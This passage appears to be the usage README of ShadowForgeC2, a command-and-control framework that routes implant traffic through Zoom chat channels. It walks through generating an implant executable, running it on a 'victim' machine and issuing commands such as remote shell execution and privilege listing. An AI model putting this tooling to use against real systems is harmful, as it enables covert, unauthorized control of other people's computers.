## Setup a Chat Channel

To set up a channel, we are supposed to generate an executable (exe) or a dynamic link library (DLL). Once an exe/dll is generated, the Teamserver creates the channel and hardcodes the Channel ID and the generated token. By default, the generated channel is private. The used API token (for Implant & Teamserver) is valid for 1 hour; This is the considerable limitation of the C2 Currently, The connection is killed after this timestamp.
```perl
(ShadowForgeC2)::> generate exe Shadow

[*] Binary Compiled and stored in dist/Shadow.exe


(ShadowForgeC2)::> 
```
The executable is stored in the `dist/` directory, And the channel is created with the name `Shadow.` The supplied Email ID in the config file is added to it.

![Pasted image 20230713161117](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/48c7b516-9d4d-40ad-bbac-85ded2dad50e)


Executing the executable on the victim's computer, we get our first message on Zoom Channel, that an Implant is checked in, along with the Channel Name. 

![Pasted image 20230713161756](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/1aea1a83-556b-4ca7-9e89-21320efbe9a4)

To interact from Teamserver, we can use this command:
```bash
interact Shadow
```
As the Implant is checked, we can execute commands. 
```bash
getuid
```

![Pasted image 20230713161936](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/f57e8fb6-be5b-4f3e-ba24-e926891429b4)


## List Channels
Use this command to get a list of all channels stored in DB.
```bash
allchannels
```
![Pasted image 20230713163313](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/69888371-b4ec-49ca-a00e-408669655997)


Use this command to delete/list a particular channel
```bash
channel list Test
```
![Pasted image 20230713163422](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/cae8061b-3c3d-401e-9583-fe3e3452c7a1)

```bash
channel delete Test
```

![Pasted image 20230713163446](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/13690c24-ac3d-4413-8fe1-b2cbbdfaea15)

* Note: The delete is only used for local DB, the Teamserver doesn't have the functionality to delete from Zoom Account; To delete the channel completely, delete from Zoom Client App.

## List of commands

| Command  | Syntax                  | Description                           |
| -------- | ----------------------- | ------------------------------------- |
| getuid   | `getuid`                | prints the User ID                    |
| getprivs | `getprivs`              | prints all current privileges         |
| ps       | `ps`                    | Prints running process                |
| cd       | `cd [DIRECTORY]`        | change directory                      |
| cp       | `cp [FILE1] [FILE2]`    | Copy a file                           |
| ls       | `ls [DIRECTORY]`        | List a Directory                      |
| pwd      | `pwd`                   | Prints current working directory      |
| mkdir    | `mkdir [DIRECTORY]`     | Creates a new directory               |
| rm       | `rm [FILE/DIRECTORY]`   | Removes a file/directory              |
| shell    | `shell [SHELL COMMAND]` | Executes a shell command (fork & run) |
| exit     | `exit`                  | Kills the Implant                     | 

![Pasted image 20230713164119](https://github.com/0xEr3bus/ShadowForgeC2/assets/71999752/1113ce9e-ca5c-40a2-9a18-4e5984345dbe)